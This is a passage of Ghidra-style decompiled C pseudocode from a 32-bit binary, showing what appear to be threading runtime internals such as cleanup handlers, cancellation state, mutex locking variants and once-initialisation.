
{
  (*(code *)(PTR_LAB_00468b60 + -0x6ab8))();
  return;
}

// ---- FUN_00409dd8 @ 00409dd8 ----

void FUN_00409dd8(undefined4 param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x7130))();
  *(undefined4 *)(iVar1 + 0x20) = param_1;
  if (*(int *)(iVar1 + 0x24) != 0) {
    (*(code *)PTR_FUN_00469258)(*(int *)(iVar1 + 0x24),1);
  }
  return;
}

// ---- FUN_00409e38 @ 00409e38 ----

void FUN_00409e38(void)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)PTR_FUN_00469224)(0);
  *(undefined4 *)(PTR_00468b48 + -0x477c) = uVar1;
  return;
}

// ---- FUN_00409e84 @ 00409e84 ----

undefined4 FUN_00409e84(uint param_1,int param_2,undefined4 *param_3)

{
  undefined *puVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined *puVar6;
  
  puVar6 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar6,0);
  iVar5 = *(int *)(puVar6 + 8);
  if ((iVar5 == 0) || (*(uint *)(iVar5 + 0x10) != param_1)) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    uVar2 = 3;
  }
  else {
    iVar3 = (*(code *)PTR_FUN_0046924c)(*(undefined4 *)(iVar5 + 0x14),param_2,param_3);
    puVar1 = PTR_FUN_00468f0c;
    if (iVar3 == -1) {
      (*(code *)PTR_FUN_00468f0c)(puVar6);
      puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      uVar2 = *puVar4;
    }
    else {
      uVar2 = 0;
      if (param_2 != 0) {
        uVar2 = *param_3;
      }
      *(undefined4 *)(iVar5 + 0x18) = uVar2;
      (*(code *)puVar1)(puVar6);
      uVar2 = 0;
      if (-1 < *(int *)PTR_DAT_004690a4) {
        (*(code *)PTR_FUN_00469108)(*(undefined4 *)(iVar5 + 0x18));
        uVar2 = 0;
      }
    }
  }
  return uVar2;
}

// ---- FUN_00409fe4 @ 00409fe4 ----

undefined4 FUN_00409fe4(uint param_1,int *param_2,undefined4 param_3)

{
  bool bVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined *puVar6;
  
  puVar6 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar6,0);
  iVar5 = *(int *)(puVar6 + 8);
  bVar1 = true;
  if (iVar5 != 0) {
    bVar1 = *(uint *)(iVar5 + 0x10) != param_1;
  }
  if (bVar1) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    uVar2 = 3;
  }
  else {
    uVar2 = *(undefined4 *)(iVar5 + 0x14);
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    iVar5 = (*(code *)PTR_FUN_00469238)(uVar2);
    if ((iVar5 != -1) && (iVar3 = (*(code *)PTR_FUN_00469308)(uVar2,param_3), iVar3 != -1)) {
      *param_2 = iVar5;
      return 0;
    }
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar2 = *puVar4;
  }
  return uVar2;
}

// ---- FUN_0040a110 @ 0040a110 ----

undefined * FUN_0040a110(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_0040a1a0 @ 0040a1a0 ----

void FUN_0040a1a0(undefined4 *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  for (puVar2 = *(undefined4 **)(iVar1 + 0x3c); (puVar2 != (undefined4 *)0x0 && (param_1 < puVar2));
      puVar2 = (undefined4 *)puVar2[3]) {
    (*(code *)*puVar2)(puVar2[1]);
  }
  if (*(int *)(iVar1 + 0x174) != 0) {
    (*(code *)PTR_FUN_00468f08)();
    return;
  }
  return;
}

// ---- FUN_0040a258 @ 0040a258 ----

void FUN_0040a258(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  *param_1 = param_2;
  param_1[1] = param_3;
  param_1[2] = (int)*(char *)(iVar1 + 0x41);
  puVar2 = *(undefined4 **)(iVar1 + 0x3c);
  param_1[3] = puVar2;
  if ((puVar2 != (undefined4 *)0x0) && (puVar2 <= param_1)) {
    param_1[3] = 0;
  }
  *(undefined4 **)(iVar1 + 0x3c) = param_1;
  *(undefined1 *)(iVar1 + 0x41) = 0;
  return;
}

// ---- FUN_0040a2f0 @ 0040a2f0 ----

void FUN_0040a2f0(undefined4 *param_1,int param_2)

{
  int iVar1;
  
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
  }
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  *(undefined4 *)(iVar1 + 0x3c) = param_1[3];
  return;
}

// ---- FUN_0040a360 @ 0040a360 ----

void FUN_0040a360(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  *param_1 = param_2;
  param_1[1] = param_3;
  puVar2 = *(undefined4 **)(iVar1 + 0x3c);
  param_1[3] = puVar2;
  if ((puVar2 != (undefined4 *)0x0) && (puVar2 <= param_1)) {
    param_1[3] = 0;
  }
  *(undefined4 **)(iVar1 + 0x3c) = param_1;
  return;
}

// ---- FUN_0040a3e8 @ 0040a3e8 ----

void FUN_0040a3e8(undefined4 *param_1,int param_2)

{
  int iVar1;
  undefined1 auStack_28 [16];
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
  }
  *(undefined4 *)(iVar1 + 0x3c) = param_1[3];
  *(char *)(iVar1 + 0x41) = (char)param_1[2];
  if ((*(char *)(iVar1 + 0x42) != '\0') && ((*(uint *)(iVar1 + 0x40) & 0xffff0000) == 0x10000)) {
    (*(code *)PTR_FUN_00469288)(0xffffffff,auStack_28);
  }
  return;
}

// ---- FUN_0040a498 @ 0040a498 ----

void FUN_0040a498(void)

{
  int iVar1;
  undefined1 auStack_20 [16];
  
  iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
  if ((*(char *)(iVar1 + 0x42) != '\0') && (*(char *)(iVar1 + 0x40) == '\0')) {
    (*(code *)PTR_FUN_00469288)(0xffffffff,auStack_20);
  }
  return;
}

// ---- FUN_0040a508 @ 0040a508 ----

undefined4 FUN_0040a508(uint param_1,int *param_2)

{
  int iVar1;
  undefined1 auStack_28 [16];
  
  if (param_1 < 2) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
    if (param_2 != (int *)0x0) {
      *param_2 = (int)*(char *)(iVar1 + 0x41);
    }
    *(char *)(iVar1 + 0x41) = (char)param_1;
    if ((*(char *)(iVar1 + 0x42) == '\0') || ((*(uint *)(iVar1 + 0x40) & 0xffff0000) != 0x10000)) {
      return 0;
    }
    (*(code *)PTR_FUN_00469288)(0xffffffff,auStack_28);
  }
  return 0x16;
}

// ---- FUN_0040a5bc @ 0040a5bc ----

undefined4 FUN_0040a5bc(uint param_1,int *param_2)

{
  int iVar1;
  undefined1 auStack_28 [16];
  
  if (param_1 < 2) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x5ef0))();
    if (param_2 != (int *)0x0) {
      *param_2 = (int)*(char *)(iVar1 + 0x40);
    }
    *(char *)(iVar1 + 0x40) = (char)param_1;
    if ((*(char *)(iVar1 + 0x42) == '\0') || ((*(uint *)(iVar1 + 0x40) & 0xffff0000) != 0x10000)) {
      return 0;
    }
    (*(code *)PTR_FUN_00469288)(0xffffffff,auStack_28);
  }
  return 0x16;
}

// ---- FUN_0040a670 @ 0040a670 ----

undefined4 FUN_0040a670(uint param_1)

{
  char cVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  int iVar4;
  int iVar5;
  undefined *puVar6;
  
  puVar6 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar6,0);
  iVar4 = *(int *)(puVar6 + 8);
  if ((iVar4 == 0) || (*(uint *)(iVar4 + 0x10) != param_1)) {
    (*(code *)PTR_FUN_00468f0c)(puVar6);
    uVar2 = 3;
  }
  else {
    cVar1 = *(char *)(iVar4 + 0x42);
    *(undefined1 *)(iVar4 + 0x42) = 1;
    if ((*(char *)(iVar4 + 0x40) == '\x01') || (cVar1 != '\0')) {
      (*(code *)PTR_FUN_00468f0c)(puVar6);
    }
    else {
      puVar3 = *(undefined4 **)(iVar4 + 0x1bc);
      uVar2 = *(undefined4 *)(iVar4 + 0x14);
      iVar5 = 0;
      if (puVar3 != (undefined4 *)0x0) {
        iVar5 = (*(code *)puVar3[1])(*puVar3,iVar4);
        *(char *)(iVar4 + 0x1b8) = (char)iVar5;
      }
      (*(code *)PTR_FUN_00468f0c)(puVar6);
      if (iVar5 == 0) {
        (*(code *)PTR_FUN_00469148)(uVar2,*(undefined4 *)PTR_DAT_00468e00);
      }
      else {
        (*(code *)PTR_FUN_00469384)(iVar4);
      }
    }
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_0040a7d0 @ 0040a7d0 ----

void FUN_0040a7d0(int *param_1,int param_2)

{
  int iVar1;
  
  do {
    iVar1 = *param_1;
    if (iVar1 == 0) {
LAB_0040a80c:
      *param_1 = param_2;
      return;
    }
    if (*(int *)(iVar1 + 0x18) < *(int *)(param_2 + 0x18)) {
      *(int *)(param_2 + 8) = iVar1;
      goto LAB_0040a80c;
    }
    param_1 = (int *)(iVar1 + 8);
  } while( true );
}

// ---- thunk_FUN_0040a83c @ 0040a814 ----

undefined4 thunk_FUN_0040a83c(int *param_1,int param_2)

{
  int iVar1;
  
  while( true ) {
    iVar1 = *param_1;
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == param_2) break;
    param_1 = (int *)(iVar1 + 8);
  }
  *param_1 = *(int *)(iVar1 + 8);
  *(undefined4 *)(iVar1 + 8) = 0;
  return 1;
}

// ---- FUN_0040a83c @ 0040a83c ----

undefined4 FUN_0040a83c(int *param_1,int param_2)

{
  int iVar1;
  
  while( true ) {
    iVar1 = *param_1;
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == param_2) break;
    param_1 = (int *)(iVar1 + 8);
  }
  *param_1 = *(int *)(iVar1 + 8);
  *(undefined4 *)(iVar1 + 8) = 0;
  return 1;
}

// ---- FUN_0040a858 @ 0040a858 ----

undefined4 FUN_0040a858(undefined4 *param_1)

{
  param_1[2] = 0;
  *param_1 = 0;
  param_1[1] = 0;
  return 0;
}

// ---- FUN_0040a8bc @ 0040a8bc ----

void FUN_0040a8bc(int param_1,int param_2)

{
  undefined *UNRECOVERED_JUMPTABLE;
  
  if (param_2 == 0) {
    (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(param_1 + 0x1c),param_1);
  }
  else if (*(char *)(param_1 + 0x40) != '\0') {
    return;
  }
  UNRECOVERED_JUMPTABLE = PTR_FUN_00468f0c;
  *(int *)(param_1 + 0x1bc) = param_2;
  if (param_2 != 0) {
    return;
  }
  (*(code *)UNRECOVERED_JUMPTABLE)(*(undefined4 *)(param_1 + 0x1c));
  return;
}

// ---- thunk_FUN_00409154 @ 0040a954 ----

void thunk_FUN_00409154(void)

{
  (*(code *)PTR_FUN_00469384)();
  return;
}

// ---- FUN_0040a970 @ 0040a970 ----

undefined4 FUN_0040a970(int param_1)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  
  (*(code *)PTR_FUN_004692a8)(param_1,0);
  puVar1 = PTR_FUN_00468f0c;
  iVar3 = *(int *)(param_1 + 8);
  *(undefined4 *)(param_1 + 8) = 0;
  (*(code *)puVar1)(param_1);
  while (iVar3 != 0) {
    iVar2 = *(int *)(iVar3 + 8);
    *(undefined1 *)(iVar3 + 0x1b9) = 1;
    *(undefined4 *)(iVar3 + 8) = 0;
    (*(code *)(PTR_LAB_00468b60 + -0x56ac))(iVar3);
    iVar3 = iVar2;
  }
  return 0;
}

// ---- FUN_0040aa0c @ 0040aa0c ----

undefined * FUN_0040aa0c(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_0040aa9c @ 0040aa9c ----

undefined4 FUN_0040aa9c(int param_1,undefined4 param_2)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)(PTR_LAB_00468b60 + -0x55f4))();
  (*(code *)PTR_FUN_004692a8)(param_1,uVar1);
  uVar1 = (*(code *)(PTR_LAB_00468b60 + -0x57ec))(param_1 + 8,param_2);
  (*(code *)PTR_FUN_00468f0c)(param_1);
  return uVar1;
}

// ---- thunk_FUN_0040917c @ 0040ab38 ----

void thunk_FUN_0040917c(void)

{
  (*(code *)PTR_FUN_0046916c)();
  return;
}

// ---- FUN_0040ae88 @ 0040ae88 ----

undefined4 FUN_0040ae88(int param_1,int param_2)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  undefined1 auStack_38 [16];
  int local_1c;
  undefined *local_18;
  
  iVar2 = (*(code *)(PTR_LAB_00468b60 + -0x55f4))();
  puVar1 = PTR_LAB_00468b60;
  if (((*(int *)(param_2 + 0xc) == 3) || (*(int *)(param_2 + 0xc) == 0)) ||
     (uVar3 = 0x16, *(int *)(param_2 + 8) == iVar2)) {
    local_18 = PTR_LAB_00468b60 + -0x5564;
    *(undefined1 *)(iVar2 + 0x1b9) = 0;
    local_1c = param_1;
    (*(code *)(puVar1 + -0x5744))(iVar2,&local_1c);
    (*(code *)PTR_FUN_004692a8)(param_1,iVar2);
    if ((*(char *)(iVar2 + 0x42) == '\0') || (iVar4 = 1, *(char *)(iVar2 + 0x40) != '\0')) {
      (*(code *)(PTR_LAB_00468b60 + -0x5830))(param_1 + 8,iVar2);
      iVar4 = 0;
    }
    (*(code *)PTR_FUN_00468f0c)(param_1);
    if (iVar4 == 0) {
      (*(code *)PTR_FUN_00469164)(param_2);
      iVar4 = 0;
      while (((*(code *)(PTR_LAB_00468b60 + -0x54c8))(iVar2), *(char *)(iVar2 + 0x1b9) == '\0' &&
             ((*(char *)(iVar2 + 0x1b8) == '\0' || (*(char *)(iVar2 + 0x40) != '\0'))))) {
        iVar4 = iVar4 + 1;
      }
      (*(code *)(PTR_LAB_00468b60 + -0x5744))(iVar2,0);
      puVar1 = PTR_FUN_0046934c;
      if (*(char *)(iVar2 + 0x1b8) == '\0') goto LAB_0040b0c8;
      if (*(char *)(iVar2 + 0x40) != '\0') goto LAB_0040b0c8;
      *(undefined1 *)(iVar2 + 0x1b8) = 0;
      (*(code *)puVar1)(param_2);
    }
    else {
      (*(code *)(PTR_LAB_00468b60 + -0x5744))(iVar2,0);
    }
    (*(code *)PTR_FUN_00469288)(0xffffffff,auStack_38);
    do {
      (*(code *)(PTR_LAB_00468b60 + -0x56ac))(iVar2);
LAB_0040b0c8:
      iVar4 = iVar4 + -1;
    } while (iVar4 != -1);
    (*(code *)PTR_FUN_0046934c)(param_2);
    uVar3 = 0;
  }
  return uVar3;
}

// ---- FUN_0040b104 @ 0040b104 ----

undefined4 FUN_0040b104(int param_1)

{
  undefined *puVar1;
  int iVar2;
  
  (*(code *)PTR_FUN_004692a8)(param_1,0);
  puVar1 = PTR_FUN_00468f0c;
  iVar2 = *(int *)(param_1 + 8);
  if (iVar2 != 0) {
    *(undefined4 *)(param_1 + 8) = *(undefined4 *)(iVar2 + 8);
    *(undefined4 *)(iVar2 + 8) = 0;
  }
  (*(code *)puVar1)(param_1);
  if (iVar2 != 0) {
    *(undefined1 *)(iVar2 + 0x1b9) = 1;
    (*(code *)(PTR_LAB_00468b60 + -0x56ac))(iVar2);
  }
  return 0;
}

// ---- FUN_0040b1a0 @ 0040b1a0 ----

void FUN_0040b1a0(void)

{
  return;
}

// ---- FUN_0040b1a8 @ 0040b1a8 ----

void FUN_0040b1a8(void)

{
  return;
}

// ---- FUN_0040b1b0 @ 0040b1b0 ----

void FUN_0040b1b0(void)

{
  return;
}

// ---- FUN_0040b1c0 @ 0040b1c0 ----

void FUN_0040b1c0(void)

{
  int iVar1;
  undefined1 auStack_10 [8];
  
  (*(code *)PTR_FUN_00469010)(auStack_10);
  (*(code *)PTR_FUN_004692e0)(auStack_10,1);
  iVar1 = *(int *)PTR_PTR_00469130;
  while( true ) {
    if (iVar1 == 0) break;
    (*(code *)PTR_FUN_00469274)(iVar1 + 0x38,auStack_10);
    iVar1 = *(int *)(iVar1 + 0x20);
  }
  (*(code *)PTR_FUN_004693a8)(auStack_10);
  return;
}

// ---- FUN_0040b270 @ 0040b270 ----

undefined4 FUN_0040b270(int *param_1)

{
  int iVar1;
  
  do {
    if (*param_1 != 0) {
      return 0x10;
    }
    iVar1 = *param_1;
    if (iVar1 == 0) {
      *param_1 = 1;
    }
  } while (iVar1 != 0);
  return 0;
}

// ---- FUN_0040b2b8 @ 0040b2b8 ----

undefined4 FUN_0040b2b8(int *param_1)

{
  int iVar1;
  
  do {
    if (*param_1 != 0) {
      return 0x10;
    }
    iVar1 = *param_1;
    if (iVar1 == 0) {
      *param_1 = 1;
    }
  } while (iVar1 != 0);
  return 0;
}

// ---- FUN_0040b300 @ 0040b300 ----

undefined4 FUN_0040b300(int param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  
  uVar1 = 3;
  *(undefined4 *)(param_1 + 0x10) = 0;
  *(undefined4 *)(param_1 + 0x14) = 0;
  if (param_2 != (undefined4 *)0x0) {
    uVar1 = *param_2;
  }
  *(undefined4 *)(param_1 + 0xc) = uVar1;
  *(undefined4 *)(param_1 + 8) = 0;
  *(undefined4 *)(param_1 + 4) = 0;
  return 0;
}

// ---- FUN_0040b384 @ 0040b384 ----

undefined4 FUN_0040b384(undefined4 *param_1)

{
  *param_1 = 3;
  return 0;
}

// ---- FUN_0040b394 @ 0040b394 ----

undefined4 FUN_0040b394(void)

{
  return 0;
}

// ---- FUN_0040b39c @ 0040b39c ----

undefined4 FUN_0040b39c(uint *param_1,uint param_2)

{
  undefined4 uVar1;
  
  uVar1 = 0x16;
  if (param_2 < 4) {
    *param_1 = param_2;
    uVar1 = 0;
  }
  return uVar1;
}

// ---- FUN_0040b3f4 @ 0040b3f4 ----

void FUN_0040b3f4(void)

{
  (*(code *)PTR_FUN_00469274)(PTR_00468b48 + -0x4770,0);
  (*(code *)PTR_FUN_00469048)(PTR_00468b48 + -0x4758,0);
  if (*(int *)(PTR_00468b48 + -0x474c) < 0x7ffffffc) {
    *(int *)(PTR_00468b48 + -0x474c) = *(int *)(PTR_00468b48 + -0x474c) + 4;
  }
  else {
    *(undefined4 *)(PTR_00468b48 + -0x474c) = 0;
  }
  return;
}

// ---- FUN_0040b480 @ 0040b480 ----

undefined * FUN_0040b480(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_0040b510 @ 0040b510 ----

undefined4 FUN_0040b510(int param_1)

{
  int iVar1;
  code *pcVar2;
  
  iVar1 = *(int *)(param_1 + 0xc);
  if (iVar1 == 1) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
    pcVar2 = (code *)PTR_FUN_00468f0c;
    if (*(int *)(param_1 + 8) != iVar1) {
      return 1;
    }
    if (0 < *(int *)(param_1 + 4)) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      return 0;
    }
    *(undefined4 *)(param_1 + 8) = 0;
  }
  else {
    if (1 < iVar1) {
      if (iVar1 == 2) {
        iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
        pcVar2 = (code *)PTR_FUN_004691d0;
        if (*(int *)(param_1 + 8) != iVar1) {
          return 1;
        }
        if (*(int *)(param_1 + 0x10) == 0) {
          return 1;
        }
        *(undefined4 *)(param_1 + 8) = 0;
      }
      else {
        pcVar2 = (code *)PTR_FUN_004691d0;
        if (iVar1 != 3) {
          return 0x16;
        }
      }
      (*pcVar2)(param_1 + 0x10);
      return 0;
    }
    pcVar2 = (code *)PTR_FUN_00468f0c;
    if (iVar1 != 0) {
      return 0x16;
    }
  }
  (*pcVar2)(param_1 + 0x10);
  return 0;
}

// ---- FUN_0040b644 @ 0040b644 ----

void FUN_0040b644(void)

{
  (*(code *)PTR_FUN_00469164)(PTR_00468b48 + -0x4770);
  return;
}

// ---- FUN_0040b664 @ 0040b664 ----

int FUN_0040b664(int param_1)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar3 = *(int *)(param_1 + 0xc);
  if (iVar3 == 1) {
    iVar3 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
    iVar1 = 0;
    if (*(int *)(param_1 + 8) == iVar3) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
    else {
      iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4d90))(param_1 + 0x10);
      if (iVar1 == 0) {
        *(int *)(param_1 + 8) = iVar3;
        *(undefined4 *)(param_1 + 4) = 0;
      }
    }
  }
  else if (iVar3 < 2) {
    if (iVar3 == 0) {
      UNRECOVERED_JUMPTABLE = (code *)(PTR_LAB_00468b60 + -0x4d90);
LAB_0040b790:
      iVar3 = (*UNRECOVERED_JUMPTABLE)(param_1 + 0x10);
      return iVar3;
    }
    iVar1 = 0x16;
  }
  else if (iVar3 == 2) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4d48))(param_1 + 0x10);
    if (iVar1 == 0) {
      uVar2 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
      *(undefined4 *)(param_1 + 8) = uVar2;
    }
  }
  else {
    if (iVar3 == 3) {
      UNRECOVERED_JUMPTABLE = (code *)(PTR_LAB_00468b60 + -0x4d48);
      goto LAB_0040b790;
    }
    iVar1 = 0x16;
  }
  return iVar1;
}

// ---- FUN_0040b7c4 @ 0040b7c4 ----

undefined4 FUN_0040b7c4(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  
  if (*(uint *)(param_2 + 4) < 1000000000) {
    iVar2 = *(int *)(param_1 + 0xc);
    if (iVar2 == 1) {
      iVar2 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
      if (*(int *)(param_1 + 8) == iVar2) {
        uVar3 = 0;
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
      }
      else {
        (*(code *)PTR_FUN_004692a8)(param_1 + 0x10,iVar2);
        uVar3 = 0;
        *(int *)(param_1 + 8) = iVar2;
        *(undefined4 *)(param_1 + 4) = 0;
      }
    }
    else if (iVar2 < 2) {
      if (iVar2 == 0) {
        (*(code *)PTR_FUN_004692a8)(param_1 + 0x10,0);
        uVar3 = 0;
      }
      else {
        uVar3 = 0x16;
      }
    }
    else {
      if (iVar2 == 2) {
        iVar2 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
        if (*(int *)(param_1 + 8) == iVar2) {
          return 0x2d;
        }
        iVar1 = (*(code *)PTR_FUN_00468ebc)(param_1 + 0x10,iVar2,param_2);
        if (iVar1 != 0) {
          *(int *)(param_1 + 8) = iVar2;
          return 0;
        }
      }
      else {
        if (iVar2 != 3) {
          return 0x16;
        }
        iVar2 = (*(code *)PTR_FUN_00468ebc)(param_1 + 0x10,0,param_2);
        if (iVar2 != 0) {
          return 0;
        }
      }
      uVar3 = 0x91;
    }
  }
  else {
    uVar3 = 0x16;
  }
  return uVar3;
}

// ---- FUN_0040b960 @ 0040b960 ----

undefined4 FUN_0040b960(int param_1)

{
  int iVar1;
  code *pcVar2;
  
  iVar1 = *(int *)(param_1 + 0xc);
  if (iVar1 == 1) {
    iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
    if (*(int *)(param_1 + 8) == iVar1) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
      return 0;
    }
    (*(code *)PTR_FUN_004692a8)(param_1 + 0x10,iVar1);
    *(int *)(param_1 + 8) = iVar1;
    *(undefined4 *)(param_1 + 4) = 0;
    return 0;
  }
  if (iVar1 < 2) {
    pcVar2 = (code *)PTR_FUN_004692a8;
    if (iVar1 != 0) {
      return 0x16;
    }
  }
  else {
    if (iVar1 == 2) {
      iVar1 = (*(code *)(PTR_LAB_00468b60 + -0x4b80))();
      if (*(int *)(param_1 + 8) == iVar1) {
        return 0x2d;
      }
      (*(code *)PTR_FUN_0046910c)(param_1 + 0x10,iVar1);
      *(int *)(param_1 + 8) = iVar1;
      return 0;
    }
    pcVar2 = (code *)PTR_FUN_0046910c;
    if (iVar1 != 3) {
      return 0x16;
    }
  }
  (*pcVar2)(param_1 + 0x10,0);
  return 0;
}

// ---- FUN_0040bab0 @ 0040bab0 ----

void FUN_0040bab0(void)

{
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x4770);
  return;
}

// ---- FUN_0040bad0 @ 0040bad0 ----

undefined4 FUN_0040bad0(uint *param_1,code *param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  uint uVar4;
  undefined1 auStack_28 [16];
  
  if (*param_1 != 2) {
    (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x4770);
    if (((*param_1 & 3) == 1) && ((*param_1 & 0xfffffffc) != *(uint *)(PTR_00468b48 + -0x474c))) {
      *param_1 = 0;
    }
    while( true ) {
      puVar2 = PTR_FUN_00469164;
      puVar1 = PTR_00468b48;
      uVar4 = *param_1;
      if ((uVar4 & 3) != 1) break;
      (*(code *)PTR_FUN_00468e54)(PTR_00468b48 + -0x4758,PTR_00468b48 + -0x4770);
    }
    if (uVar4 == 0) {
      puVar3 = PTR_00468b48 + -0x4770;
      *param_1 = *(uint *)(PTR_00468b48 + -0x474c) | 1;
      (*(code *)puVar2)(puVar3);
      (*(code *)PTR_FUN_00468eb8)(auStack_28,PTR_LAB_00468b60 + -0x4380,param_1);
      (*param_2)();
      (*(code *)PTR_FUN_004692ac)(auStack_28,0);
      (*(code *)PTR_FUN_0046934c)(puVar1 + -0x4770);
      *param_1 = 2;
    }
    (*(code *)PTR_FUN_00469164)(PTR_00468b48 + -0x4770);
    if (uVar4 == 0) {
      (*(code *)PTR_FUN_00469120)(PTR_00468b48 + -0x4758);
    }
  }
  return 0;
}

// ---- FUN_0040bc80 @ 0040bc80 ----

void FUN_0040bc80(undefined4 *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x4770);
  puVar2 = PTR_FUN_00469164;
  *param_1 = 0;
  (*(code *)puVar2)(puVar1 + -0x4770);
  (*(code *)PTR_FUN_00469120)(PTR_00468b48 + -0x4758);
  return;
}

// ---- FUN_0040bcf0 @ 0040bcf0 ----

void FUN_0040bcf0(int param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 auStack_30 [4];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStack_30 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStack_30 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStack_30)))) {
    if (*(int *)PTR_DAT_00469124 == 0) {
      puVar1 = (undefined *)(((uint)auStack_30 | 0x1fffff) - 0x1df);
    }
    else {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
    }
  }
  puVar2 = *(undefined4 **)(puVar1 + 0x3c);
  while( true ) {
    if ((puVar2 == (undefined4 *)0x0) || (*(undefined4 **)(param_1 + 4) <= puVar2))
    goto LAB_0040be1c;
    if (puVar2 <= auStack_30) break;
    (*(code *)*puVar2)(puVar2[1]);
    puVar2 = (undefined4 *)puVar2[3];
  }
  puVar2 = (undefined4 *)0x0;
LAB_0040be1c:
  *(undefined4 **)(puVar1 + 0x3c) = puVar2;
  if ((*(uint *)(puVar1 + 0x54) != 0) && (*(uint *)(puVar1 + 0x54) < *(uint *)(param_1 + 4))) {
